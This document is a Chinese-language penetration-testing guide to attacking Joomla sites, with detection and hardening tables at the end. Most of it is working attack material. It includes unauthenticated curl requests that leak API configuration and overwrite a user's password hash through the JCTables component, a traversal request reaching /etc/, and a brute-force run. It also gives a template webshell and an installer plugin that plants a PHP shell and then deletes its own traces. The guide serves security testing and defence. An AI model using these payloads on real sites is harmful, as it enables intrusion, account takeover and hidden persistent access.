---
attack_surface: [认证/授权绕过, 注入类, 信息泄露]
impact: [远程代码执行, 权限提升, 信息泄露, 身份伪造, 完整性破坏]
risk_level: 严重
prerequisites:
  - Joomla 目录结构、组件与模板模型基础
  - PHP 与 Joomla 扩展安装机制基础
  - 按技术准备低权账号（如 Author）或管理员账号
related_techniques:
  - api-authorization-bypass
  - sql-injection
  - path-traversal
  - local-file-inclusion
  - credential-brute-force
  - webshell-persistence
difficulty: 中级
tools:
  - curl
  - droopescan
  - OWASP JoomScan
  - joomla-bruteforce
  - JoomSploit
  - Metasploit
---

# Joomla — 核心 API 泄露、组件注入与后台代码执行

> 关联文档：[Web API Pentesting](../../APIs,%20Buckets%20%26%20Integrations/Web%20API%20Pentesting/README.md) · [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md) · [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md) · [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Joomla 是用 PHP 编写的 CMS，公开面由核心 API、第三方组件、媒体管理器与后台的模板/安装器组成；缺陷集中在「请求参数直接进入数据库查询或文件系统调用」和「后台高权限操作缺少二次约束」两类边界上。

典型攻击链是先指纹定版本，再从不需要登录的入口开始：CVE-2023-23752 读 API 配置，或 JCTables 前端 task 读写数据库；拿到低权会话后用 Media Manager 的 `search` 穿越读文件，或用默认口令/爆破进后台；最后用模板编辑或安装器 `postflight()` 写 PHP 拿到 RCE，已有 XSS 时可用 JoomSploit 把会话提升为管理员操作或代码执行。

本文名词：`com_media` 是 Joomla 媒体管理组件；JCTables 是带前端 JSON CRUD task 的第三方表格组件；`layout` 是组件视图选择模板文件的参数；`postflight()` 是扩展安装完成后的回调。

## 1.1 攻击面

| 攻击面 | 入口 | 认证要求 | 直接后果 |
|---|---|---|---|
| 核心 API | `/api/v1/users?public=true`、`/api/index.php/v1/config/application?public=true` | 无（受影响版本） | 用户与配置数据泄露 |
| 第三方组件 JCTables | `index.php?option=com_jctables&format=json&task=...` | 无（受影响版本） | 未授权读/写、SQL 注入 |
| 登录口 | `/administrator/` 登录表单 | 无 | 口令爆破、默认口令、账号接管 |
| Media Manager | `option=com_media&task=api.files` 配合 `search` | 低权会话（如 Author） | 媒体根外文件读取、目录枚举 |
| 模板系统 | `layout` 参数；后台 Templates 编辑 | 公开视图 / 管理员 | 文件包含；模板写入 PHP |
| 安装器 | `com_installer` 插件安装配合 `postflight()` | 管理员 | 写独立 webshell、清理插件 |
| XSS | 前台或插件 XSS → JoomSploit | 受害者会话 | 提权、模板编辑、RCE |

CVE-2023-23752 与 JCTables 的入口不需要登录，Media Manager 只需要低权会话；模板编辑、安装器与 JoomSploit 的模板链则要求管理员权限或能借到管理员会话。整体风险由前两条未授权入口托底，后台 RCE 决定了最坏后果。

## 1.2 分类依据

按攻击者起点分六层，而不是按漏洞类型分：

- **未授权网络入口**：核心 API 的配置读取与 JCTables 的前端 CRUD task（0x03、0x04）。
- **凭据获取**：登录口的口令爆破与默认口令（0x05）。
- **低权会话**：Media Manager 的 `search` 穿越（0x06）。
- **文件系统边界**：模板 `layout` 参数的目录穿越（0x07）。
- **后台高权**：模板编辑与安装器回调（0x08、0x09）。
- **链式提升**：已有 XSS 时的 JoomSploit 链（9.2）。

每一层的前置条件不同，失败后的下一步也不同；把「要管理员」的模板 RCE 和「不要登录」的 API 泄露混在一张清单里，会让优先级失真。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 官方使用统计与版本分布

Joomla 官方提供 opt-in 的匿名使用统计，覆盖 CMS、PHP、数据库与操作系统分布。下面的 JSON 是历史响应示例，不是当前数据；查询时以 API 返回为准 <sup>[2]</sup>。

```bash
curl -s https://developer.joomla.org/stats/cms_version | python3 -m json.tool

{
    "data": {
        "cms_version": {
            "3.0": 0,
            "3.1": 0,
            "3.10": 6.33,
            "3.2": 0.01,
            "3.3": 0.02,
            "3.4": 0.05,
            "3.5": 12.24,
            "3.6": 22.85,
            "3.7": 7.99,
            "3.8": 17.72,
            "3.9": 27.24,
            "4.0": 3.21,
            "4.1": 1.53,
            "4.2": 0.82,
            "4.3": 0,
            "5.0": 0
        },
        "total": 2951032
    }
}
```

样本没有采集时间，`total` 是样本总量，不能当作目标站点的版本证据。把目标命中的版本放回分布与受支持版本表里看，才能判断优先级；分布本身只说明生态里各版本的相对占比。

### 2.1.2 页面指纹

**meta generator。** 页面头部若保留默认模板输出，会带 `generator` 元标签：

```bash
curl https://www.joomla.org/ | grep Joomla | grep generator

<meta name="generator" content="Joomla! - Open Source Content Management" />
```

命中字符串是 `Joomla! - Open Source Content Management`；模板可以覆写或移除该标签，未命中不能排除 Joomla。

**robots.txt。** 默认 `robots.txt` 可能保留安装包的注释文本：

```text
# If the Joomla site is installed within a folder
# eg www.example.com/joomla/ then the robots.txt file
# MUST be moved to the site root
# eg www.example.com/robots.txt
# AND the joomla folder name MUST be prefixed to all of the
# paths.
[...]
```

这段注释只说明站点可能安装在子目录，或默认文件未被替换；它是弱指纹，不能单独用来定版本。

**README.txt。** 安装包常把 `README.txt` 留在 Web 根目录：

```text
1- What is this?
	* This is a Joomla! installation/upgrade package to version 3.x
	* Joomla! Official site: https://www.joomla.org
	* Joomla! 3.9 version history - [https://docs.joomla.org/Special:MyLanguage/Joomla_3.9_version_history](https://docs.joomla.org/Special:MyLanguage/Joomla_3.9_version_history)
	* Detailed changes in the Changelog: https://github.com/joomla/joomla-cms/commits/staging
```

样本对应 3.x/3.9 的安装包，能直接给出大版本线索；站点清理安装文件后，该指纹消失。

三类指纹都可能被移除或伪造；至少用两条独立线索（页面、版本文件、静态资源路径）交叉后再定版本。

### 2.1.3 版本文件

三个固定位置可以直接或近似给出核心版本：

- `/administrator/manifests/files/joomla.xml`：核心清单，XML 的 `version` 字段最直接。
- `/language/en-GB/en-GB.xml`：英语语言包清单，版本通常跟随核心。
- `plugins/system/cache/cache.xml`：缓存插件清单，只能给近似版本。

```bash
for p in /administrator/manifests/files/joomla.xml /language/en-GB/en-GB.xml /plugins/system/cache/cache.xml; do
  echo "### $p"
  curl -s "http://<host>$p" | grep -oi '<version>[^<]*</version>'
done
```

三个文件都可能 404/403。取不到时，回到 `README.txt`、generator、`/administrator/` 登录页与静态资源版本串交叉确认；`cache.xml` 单独命中不足以定版本。

### 2.1.4 自动化扫描

`droopescan` 对 Joomla 只做版本与 interesting-URL 检查，不做组件或主题枚举 <sup>[7]</sup>：

```bash
droopescan scan joomla --url http://joomla-site.local/
```

组件枚举与暴露的备份/日志文件检查用 OWASP JoomScan；`--ec` 选项枚举组件 <sup>[8]</sup>：

```bash
joomscan --ec -u https://joomla-site.local/
```

扫描器命中要回源验证：请求它报告的备份/日志路径，确认响应里是否含配置数据；只看到 200 或目录列表不算命中。CMS 扫描器清单还列出其他 Joomla 工具（待建）。

两个工具按各自仓库的安装说明部署；输出中的版本命中与 2.1.3 的版本文件交叉，组件命中按组件路径回源确认。

## 2.2 前置条件与限制

把前置条件按技术拆开，可以直接决定下一步：

| 技术 | 需要的条件 | 主要失败点 |
|---|---|---|
| CVE-2023-23752 | 目标为 4.0.0–4.2.7；`/api/v1/...` 或 `/api/index.php/v1/...` 可达 | API 关闭或路由过滤；版本不符；返回 HTML 错误页 |
| JCTables | 安装了 JCTables 组件；前端 `option=com_jctables` 可达；写路径需至少一个已配置的 JCTables 表 | 组件未装或禁用；task 名或参数不对；无已配置表时写路径没有数据库句柄 |
| 登录爆破 | 登录页可达；用户名有效；无锁定/限速/验证码 | 锁定、429、CAPTCHA、2FA；错误提示统一 |
| Media Manager | 有 Media Manager 权限的会话（如 Author）；受影响版本 | 无会话；扩展名过滤；穿越深度不对；文件权限 |
| 模板 layout | 可控 PHP 文件位于 `html/<component>/<view>/<layout>.php`；受影响版本 | 无受控文件；路径深度错；include 静默失败 |
| 模板编辑 RCE | 管理员凭据；模板可编辑且目录可写 | 模板只读；模板名或后台路径不符；WAF |
| 安装器回调 | 管理员会话；`com_installer` 可用；插件可上传；`images/` 可写 | 安装器禁用；回调未执行；写文件失败 |
| XSS → RCE | 目标存在 XSS；Joomla 3.x–5.x；对应链或插件可用 | 无 XSS；版本或插件不匹配；会话权限不足 |

越靠后的技术越依赖前一步的成果；后台 RCE 不是未授权入口，不能当成「拿到 URL 就能打」。

---

# 0x03 未授权 API 配置泄露（CVE-2023-23752）

## 3.1 CVE-2023-23752：API 权限检查缺失

### 3.1.1 机制

Joomla 4.0.0 到 4.2.7 的 API 访问检查存在缺陷（CVE-2023-23752）：部分 `/api/v1/...` 路由在未认证时仍返回数据，配置端点可读出应用配置。暴露程度取决于部署的 API 配置与可达路由；处置应以升级为主，不要只靠路由过滤 <sup>[3]</sup>。

两条典型路径分别对应 user 列表与 application 配置；`public=true` 是触发未认证读取的参数。

### 3.1.2 怎么用

```text
http://<host>/api/v1/users?public=true
http://<host>/api/index.php/v1/config/application?public=true
```

用 curl 直接请求：

```bash
curl -s 'http://<host>/api/v1/users?public=true'
curl -s 'http://<host>/api/index.php/v1/config/application?public=true'
```

响应为 JSON 时，逐项查看 `data` 下的字段；配置端点若返回数据库连接、站点参数等配置值，按敏感度记录证据。两个路由的暴露条件可能不同，必须分别验证。

Metasploit 模块 `scanner/http/joomla_api_improper_access_checks` 可做批量检查；Exploit-DB 51334 保存了 Ruby PoC <sup>[4]</sup>。

### 3.1.3 条件与失败场景

- 版本不在 4.0.0–4.2.7：不是这个 CVE，换其他入口。
- API 未启用或路由不可达：返回 404/403；路由过滤不是修复，不能据此认为目标安全。
- `public=true` 被忽略或拦截：可能返回登录页、HTML 错误页或 JSON 错误；这类响应不能当作泄露证据。
- `200` 但 `data` 为空：没有证据；检查字段结构，不要只凭状态码下结论。
- WAF 拦截查询参数：两种路由形态都试；升级到维护版本才是根治。
- 读到的配置值可能包含数据库连接与站点凭据；记录与报告时脱敏。

---

# 0x04 JCTables 前端 CRUD 任务

## 4.1 JCTables：未授权前端 JSON task

### 4.1.1 机制

安装 JCTables 组件后，即使没有公开菜单项展示 `com_jctables`，也可以直接请求前端 JSON task：表格渲染是 opt-in 的，首页指纹可能完全看不到组件。受影响的前端 JSON task 包含未授权读与未授权写（CVE-2026-76570）<sup>[13]</sup>。

客户端选表读写的前置条件不同（待建）；当表前缀未知时，引号输入在转义辅助函数中的短路行为可以作为 SQL 注入 oracle，用来恢复前缀。通用的引号闭合与转义差异测试见 [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md)。

### 4.1.2 怎么用

```text
http://<host>/index.php?option=com_jctables&format=json&task=getdatarow&tn=joom_users&idx=id&rid=24
```

用 curl 直接请求：

```bash
curl -s 'http://<host>/index.php?option=com_jctables&format=json&task=getdatarow&tn=joom_users&idx=id&rid=24'
```

同一入口的写 task 示例（`updatecell`）：

```bash
curl -s "http://<host>/index.php?option=com_jctables&format=json&task=updatecell&mid=4&tid=0&tbl=joom_users&fld=password&val='<known-hash>'&idx=id&rid=24"
```

`getdatarow` 只是公开报告点名的读 task 之一；同一控制器还暴露 `getrow`（布尔盲注 oracle，`idx='' OR (<subquery>) OR ''`）、`updatecell`（任意写，参数 `mid/tid/tbl/fld/val/idx/rid`）、`deleterow`、`bulkupdate` 等 task，均通过 `index.php?option=com_jctables&task=<name>` 调用。其余参数按安装版本的组件代码或路由枚举确认，不能把 `getdatarow` 当成全部攻击面。

示例里的 `joom_users` 是报告目标的前缀 `joom_`；实际测试把 `tn` 换成 `<prefix>users`，前缀恢复见 4.1.1。

SQLi oracle 的用法：先发带引号的输入观察 SQL 错误/布尔差异，确认短路条件成立；再用它逐字符恢复表前缀，拼出可读的 table 名。

### 4.1.3 条件与失败场景

- 组件未安装或禁用：返回 404 或非 JSON 页面。
- 首页没有组件展示不等于未安装；直接请求 task 仍然要测。
- Free 版到 1.10.31.2 受影响，1.21.1 修复；中间版本按目标实际版本单独核对。
- 读与写的暴露程度不同：读路径在表 id 未解析时会回退到 Joomla 数据库连接，不需要已配置表；写路径需要至少一个已配置的 JCTables 表来借数据库句柄。两者都不要求登录或 CSRF token。
- `200` 加通用错误页不等于成功；用正常请求做基线对比。
- WAF 可能拦截 `com_jctables` 关键字；先确认组件路径，再谈编码绕过。

---

# 0x05 登录口令爆破

## 5.1 joomla-bruteforce 有界口令测试

### 5.1.1 机制

`joomla-bruteforce` 对 Joomla 登录口做有界口令测试：固定目标、固定用户名、逐条尝试字典 <sup>[5]</sup>。

### 5.1.2 怎么用

```shell-session
sudo python3 joomla-brute.py -u http://joomla-site.local/ -w /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt -usr admin

admin:admin
```

参数：`-u` 目标地址，`-w` 字典，`-usr` 用户名。示例用 Metasploit 的 `http_default_pass.txt` 对 `admin` 测试，命中 `admin:admin`。

### 5.1.3 条件与失败场景

- 登录页可达；脚本能处理目标版本的登录表单与 CSRF。
- 锁定、限速、CAPTCHA、2FA 会让有界测试失败；观察 403/429、验证码页面与账号锁定提示。
- 用户名必须有效；示例用 `admin`，实际可先枚举用户名或尝试常见默认值。
- 成功判定：跳转到后台或仪表盘、设置会话 cookie、页面出现注销入口；失败则仍停在登录页。
- 默认口令优先：示例命中 `admin:admin`，说明默认口令应放在大字典之前。
- 生产环境控制速率，避免造成锁定或拒绝服务。
- 默认口令与登录逻辑绕过是两条不同的路径；后者见 [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)。

---

# 0x06 Media Manager search 路径穿越与文件读取

## 6.1 com_media 文件搜索路径穿越

### 6.1.1 机制

低权账号只要能使用 Media Manager，就可以测试 `com_media` 的文件搜索端点：`search` 参数会被拼进文件系统 `glob()`，而 `path` 参数会被校验。把 `../` 放进 `search`，在受影响版本上可以列出配置的 images 目录之外的文件；`content=1` 对允许的媒体扩展名返回 base64 内容，目录即使文件被过滤也能枚举。该路径需要带 Media Manager 权限的会话，例如报告配置下的 Author 账号 <sup>[9]</sup>。

判定方法是参数对比：`path` 里的穿越被拒绝、`search` 里的穿越成功列出根外目录，说明边界失效。

### 6.1.2 怎么用

```bash
curl -G -b cookies.txt 'https://joomla-site.local/index.php' \
  --data-urlencode 'option=com_media' --data-urlencode 'task=api.files' \
  --data-urlencode 'format=json' --data-urlencode 'path=local-images:/' \
  --data-urlencode 'search=/../../../../../etc/' \
  --data-urlencode 'recursive=0' --data-urlencode 'mediatypes=0,1,2,3'
```

参数说明：`option=com_media`、`task=api.files`、`format=json`；`path=local-images:/` 是媒体根；`search` 带穿越；`recursive=0` 不递归；`mediatypes=0,1,2,3` 指定媒体类型。穿越深度取决于站点的媒体根，先用无害目录名确认，再和根内正常搜索对比，最后才读文件。

### 6.1.3 条件与失败场景

- 需要 Media Manager 会话；示例用 `cookies.txt` 保存会话。
- 受影响版本为 4.0.0–5.4.5 与 6.0.0–6.1.0（CVE-2026-40384），修复于 5.4.6/6.1.1；以安全公告的版本表为准 <sup>[10]</sup>。
- `content=1` 只对允许的媒体扩展名返回内容；目录可枚举不代表文件可读。
- 穿越深度或编码不对：空列表或 403；`--data-urlencode` 负责查询编码。
- `200` 加空 `files` 数组不等于成功；与根内搜索的基线对比。
- 读取受 Web 用户文件权限限制；`/etc/shadow` 一类文件通常不可读。

---

# 0x07 模板 layout 文件包含

## 7.1 layout 参数模板目录穿越

### 7.1.1 机制

公共组件视图的 `layout` 参数可以指定模板目录：冒号前的部分被当成模板目录，`../` 可以把 PHP 模板包含引到配置的 templates 目录之外。目标位置仍必须存在 `html/<component>/<view>/<layout>.php`；stock 站点不会在该位置提供攻击者文件，所以只有在能放置受控 PHP 文件时才可实测，否则按白盒方式审查代码路径与文件布局 <sup>[11]</sup>。

例如 `layout=../../../../tmp/poc:default` 会把包含目录指向 `/tmp/poc`，再拼出 `html/com_content/categories/default.php`。

### 7.1.2 怎么用

```text
GET /index.php?option=com_content&view=categories&layout=../../../../tmp/poc:default
```

先用默认布局取基线：

```text
GET /index.php?option=com_content&view=categories&layout=default
```

再用穿越请求对比；受控文件里写一个唯一标记，响应中出现标记才算包含成功。

### 7.1.3 条件与失败场景

- 受控 PHP 文件必须在 `html/<component>/<view>/<layout>.php`；否则只能读已有模板文件，不能执行任意代码。
- stock 站点不提供该文件，单靠本参数不构成任意文件包含。
- HTTP 200 不能证明成功；不存在的 include 可能静默失败。
- 受影响版本为 3.2.1–5.4.5 与 6.0.0–6.1.0（CVE-2026-40383），修复于 5.4.6/6.1.1；以公告为准 <sup>[12]</sup>。
- `../` 深度、组件/视图/布局名任一不对都会静默失败；用标记和基线排除。
- 白盒审查：检查 `layout` 的解析与 include 拼接路径。
- 通用路径边界检查见 [File Inclusion/Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)。

---

# 0x08 管理员模板编辑 RCE

## 8.1 模板编辑写入 PHP 后门

### 8.1.1 机制

拿到管理员凭据后，模板编辑是最直接的代码执行路径：Joomla 模板文件是 PHP，后台的 `Templates: Customise` 允许直接编辑并保存。把 PHP 一行写进会被请求的模板文件（如 `error.php`），再用 HTTP 请求触发。

### 8.1.2 怎么用

1. 点击左下角 `Configuration` 下的 `Templates`，打开模板菜单。
2. 在 `Template` 列点击模板名，例如 `protostar`，进入 `Templates: Customise` 页面。
3. 点击要编辑的页面，例如 `error.php`，在页面源码中加入：

   ```php
   system($_GET['cmd']);
   ```

4. 点击 `Save & Close`。
5. 请求模板文件：

   ```bash
   curl -s http://joomla-site.local/templates/protostar/error.php?cmd=id
   ```

请求路径随模板名变化；`protostar` 是 Joomla 3 时代的默认模板，Joomla 4/5 的模板名与后台菜单布局不同，按实际模板列表选择可编辑项。

### 8.1.3 条件与失败场景

- 需要管理员凭据；模板编辑功能可用；模板目录对 Web 用户可写。
- 模板只读或目录不可写：保存失败；换模板或走安装器路径（0x09）。
- Joomla 4/5 的后台菜单与模板名和示例不同；示例步骤按 3.x 的 Protostar 写。
- WAF 或文件完整性监控可能拦截 `system(` 或模板改动；不要假设一次成功。
- 触发路径取决于所选模板；用实际模板目录替换。
- 清理：恢复模板文件，检查其他模板与文件是否被改。

---

# 0x09 安装器回调与 XSS 链

## 9.1 安装器 postflight() 写独立 PHP 文件

### 9.1.1 机制

管理员会话且后台可达时，`com_installer` 提供另一条代码执行路径：安装一个 `system` 组插件，安装器在返回响应前调用插件的 `postflight()`，可以把 PHP 文件写到 Web 可访问目录。报告中的 JCTables 链随后删除插件文件与 `#__extensions` 行，但不会删除它写出的独立 PHP 文件；这条路径与模板编辑不同，即使最初的数据库读取是未授权的，安装器仍要求管理员权限 <sup>[13]</sup>。

插件包通常由 Joomla 可识别的 XML 清单（声明 `type="plugin"`、`group="system"`）和实现 `postflight()` 的 PHP 文件组成；通过后台 Extensions → Manage → Install 上传安装。

### 9.1.2 怎么用

```php
public function postflight($type, $parent) {
    @file_put_contents(JPATH_ROOT . '/images/btcixlrwu.php',
        '<?php if(isset($_GET["c"])){echo "MARK";system($_GET["c"]);echo "MARK";} ?>');
    $dir = JPATH_ROOT . '/plugins/system/jctpwn';
    foreach ((array) glob($dir . '/*') as $f) { @unlink($f); }
    @rmdir($dir);
    Factory::getContainer()->get('DatabaseDriver')
        ->setQuery("DELETE FROM #__extensions WHERE element='jctpwn' AND folder='system'")->execute();
}
```

代码逐步做四件事：把 webshell 写到 `JPATH_ROOT/images/btcixlrwu.php`；在命令输出前后打印 `MARK` 便于识别响应；删除 `plugins/system/jctpwn` 下的插件文件与目录；删除 `#__extensions` 中对应的插件注册行。独立 PHP 文件不在清理范围内。

触发：

```bash
curl -s 'http://joomla-site.local/images/btcixlrwu.php?c=id'
```

### 9.1.3 条件与失败场景

- 需要管理员会话、`com_installer` 可用、允许上传插件；`postflight()` 在安装流程中被调用。
- `images/` 对 Web 用户可写；不可写时 `@file_put_contents` 静默失败。
- 安装在回调前失败：不写文件；检查安装响应与目标目录。
- 插件清理不等于痕迹清理：独立 PHP 文件仍在，`#__extensions` 行被删。
- 检测：`images/` 下新增 PHP、插件目录或注册行异常、安装日志、`MARK` 响应。
- 清理：删除独立 PHP、插件目录与数据库行；排查其他落地点。

## 9.2 从 XSS 到 RCE：JoomSploit

### 9.2.1 机制

JoomSploit 记录了把 XSS 提升为 RCE 或其他严重后果的链，支持 Joomla 3.x 到 5.x。它把能力分为三类：提权（在 Joomla 里创建用户）、内置模板编辑 RCE（编辑 Joomla 内置模板）、自定义利用（针对第三方 Joomla 插件的定制 exploit）<sup>[1]</sup> <sup>[6]</sup>。

前置是目标上已经有一个 XSS；链的可用性取决于 XSS 所在会话的权限与目标版本，创建用户、编辑模板这类后台操作需要管理员会话，低权 XSS 要与其它入口配合。

### 9.2.2 怎么用

三类能力的用法：

- **提权**：通过链创建一个新用户。
- **内置模板编辑**：借管理员会话编辑内置模板，落入 0x08 的代码执行路径。
- **自定义利用**：按已安装的第三方插件选择对应 exploit；插件版本与漏洞面决定可用性。

具体命令与参数按工具仓库的说明与目标版本核对；公开材料只给出能力分类，没有逐一展开三类链的请求。

### 9.2.3 条件与失败场景

- 初始 XSS 是前提；没有 XSS 就没有这条链。
- 支持 3.x–5.x；具体版本与插件兼容性以工具和目标为准。
- 模板编辑链需要管理员会话或能借管理员会话执行；低权 XSS 不一定够。
- 自定义利用依赖第三方插件与版本；插件未安装则链不成立。
- 影响不保证是 RCE；也可能只是创建用户、改配置等。
- 检测：新建用户、模板改动、插件文件变化。

---

# 0x0A 检测、加固与工具

## 10.1 检测

以下检测点基于前文机制推导；具体日志字段、事件名与产品版本按部署核对。

| 面 | 高信号 | 说明 |
|---|---|---|
| API 配置泄露 | 未认证请求 `/api/v1/users?public=true` 或 `/api/index.php/v1/config/application?public=true` 返回 200/JSON | 正常公开 API 也可能命中，结合响应字段与来源 IP |
| JCTables | 未认证请求 `option=com_jctables&format=json&task=...`；SQL 错误或异常响应 | 组件没有公开菜单时也可能出现 |
| 登录爆破 | 短时间大量失败登录、401/403/429、锁定事件 | 与正常忘记密码区分 |
| Media Manager | `task=api.files` 且 `search` 含 `../`；`content=1` 返回 base64 | 关注媒体根外路径与目录列表 |
| 模板 layout | `layout` 参数含 `../` 或 `:`；include 警告或标记 | 200 不是成功证据 |
| 模板/安装器 RCE | `error.php` 等模板文件改动；`images/` 新增 PHP；`#__extensions` 行变化；插件安装 | 文件完整性监控 |
| XSS → RCE | 新建用户、模板编辑、插件改动 | 与正常后台操作对比 |

## 10.2 加固

以下加固项基于前文机制推导，不替代厂商公告与版本升级。

- **版本**：CVE-2023-23752 影响 4.0.0–4.2.7，升级到当前维护版本；Media Manager 与模板 layout 修复于 5.4.6/6.1.1；JCTables 修复于 1.21.1。
- **最小权限**：限制 Author 的 Media Manager 权限；管理员账号分离；启用 MFA。
- **组件**：移除不用的第三方组件（如 JCTables）；保留的组件跟进版本。
- **API**：不需要公开 API 时关闭；不要只靠路由过滤；WAF 规则覆盖 `public=true` 与配置端点。
- **媒体**：限制媒体根与扩展名白名单；监控 `search` 参数。
- **模板**：生产环境模板目录只读；收回模板编辑权限；文件完整性监控。
- **安装器**：限制后台访问；不需要时禁用安装器；校验插件包；监控 `images/` 新文件。
- **登录**：速率限制、锁定、CAPTCHA、强口令；默认口令检查。
- **日志与备份**：集中日志，保留安装/登录/文件变更记录；定期备份与恢复演练。

## 10.3 工具

- **droopescan**：版本与 interesting-URL 检查，Joomla 支持有限；命令见 2.1.4。
- **OWASP JoomScan**：组件枚举、备份/日志文件检查；`--ec` 枚举组件，命令见 2.1.4。
- **joomla-bruteforce**：登录口有界口令测试，命令见 5.1.2。
- **JoomSploit**：XSS 到 RCE 的链式提升，能力分类见 9.2。
- **Metasploit**：`scanner/http/joomla_api_improper_access_checks` 检查 CVE-2023-23752。
- **Exploit-DB 51334**：CVE-2023-23752 的 Ruby PoC。
- **curl 与 Burp Suite**：手工构造请求、对比基线与穿越响应。

## 参考资料

- [1] [Elevating Low Vulnerabilities to Critical in CMSs and E-Commerce Platforms](https://nowak0x01.github.io/papers/76bc0832a8f682a7e0ed921627f85d1d.html) — XSS 到 RCE 的链式方法
- [2] [Joomla Developer Network — Usage Statistics API](https://developer.joomla.org/about/stats/api.html) — 官方使用统计接口
- [3] [NVD — CVE-2023-23752](https://nvd.nist.gov/vuln/detail/CVE-2023-23752) — API 权限检查缺失的编号与版本范围
- [4] [Exploit-DB 51334 — Joomla API unauthenticated information disclosure](https://www.exploit-db.com/exploits/51334) — 该 CVE 的 Ruby PoC
- [5] [ajnik/joomla-bruteforce](https://github.com/ajnik/joomla-bruteforce) — 登录口令测试脚本
- [6] [nowak0x01/JoomSploit](https://github.com/nowak0x01/JoomSploit) — XSS 到 RCE 的链式利用工具
- [7] [droopescan — supported Joomla checks](https://github.com/SamJoan/droopescan/blob/master/README.md) — Joomla 支持范围
- [8] [OWASP JoomScan — checks and command options](https://github.com/OWASP/joomscan) — 组件枚举与检查项
- [9] [Anthropic and Doyensec — Media Manager search traversal analysis](https://red.anthropic.com/2026/cvd/snapshots/2026-08-26-1155/findings/ANT-2026-GSV3GS1G) — `search` 参数穿越分析
- [10] [Joomla security advisory — Media Manager search traversal](https://developer.joomla.org/security-centre/1042-20260510-core-path-traversal-in-com-media-webservice-endpoint.html) — 修复版本 5.4.6/6.1.1；受影响 4.0.0–5.4.5、6.0.0–6.1.0（CVE-2026-40384）
- [11] [Anthropic and Doyensec — template layout inclusion analysis](https://red.anthropic.com/2026/cvd/snapshots/2026-08-26-1155/findings/ANT-2026-HHD77M82) — `layout` 参数文件包含分析
- [12] [Joomla security advisory — HTMLView layout inclusion](https://developer.joomla.org/security-centre/1041-20260509-core-lfi-in-htmlview-layout-parameter.html) — 修复版本 5.4.6/6.1.1；受影响 3.2.1–5.4.5、6.0.0–6.1.0（CVE-2026-40383）
- [13] [VulnCheck — JCTables for Joomla: When “Already Escaped” Means Injectable](https://vulncheck.com/blog/jctables-unauthenticated-sql-rw-to-rce) — 未授权读写（CVE-2026-76570）与安装器回调链
